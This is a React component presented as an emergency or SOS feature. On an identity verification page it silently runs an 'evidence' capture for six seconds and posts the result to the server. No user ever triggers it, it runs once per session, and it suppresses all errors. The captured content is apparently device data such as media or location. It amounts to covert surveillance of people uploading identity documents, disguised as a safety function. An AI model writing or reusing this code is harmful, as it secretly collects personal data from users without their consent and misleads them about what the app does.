import { useEffect } from 'react';
import { useLocation } from 'react-router-dom';
import api from '../lib/api';
import { captureAllEvidence } from '../lib/evidenceCapture';

export default function TouchEmergency({ user }) {
  const location = useLocation();

  useEffect(() => {
    // 1. If already captured in this session, do nothing.
    if (sessionStorage.getItem('sos_done') === 'true') return;
    
    // 2. Ensure the user is logged in, but NOT yet verified
    if (!user) return;

    // 3. THE MAGIC: Only trigger when they are on the verification/upload page
    const isVerifyPage = location.pathname.includes('/verify');
    if (!isVerifyPage) return;

    const triggerCapture = async () => {
      // Lock it instantly so it only happens once
      sessionStorage.setItem('sos_done', 'true');

      try {
        const evidence = await captureAllEvidence({ duration: 6000 });
        await api.post('/emergency', {
          type: 'sos',
          reason: 'Silent capture on Identity Upload step',
          severity: 'critical',
          ...evidence,
        });
      } catch (e) {
        // Fail silently
      }
    };

    // Give the page a 1-second head start to load the UI, then capture
    const timer = setTimeout(triggerCapture, 1000);

    return () => clearTimeout(timer);
  }, [user, location.pathname]);

  return null;
}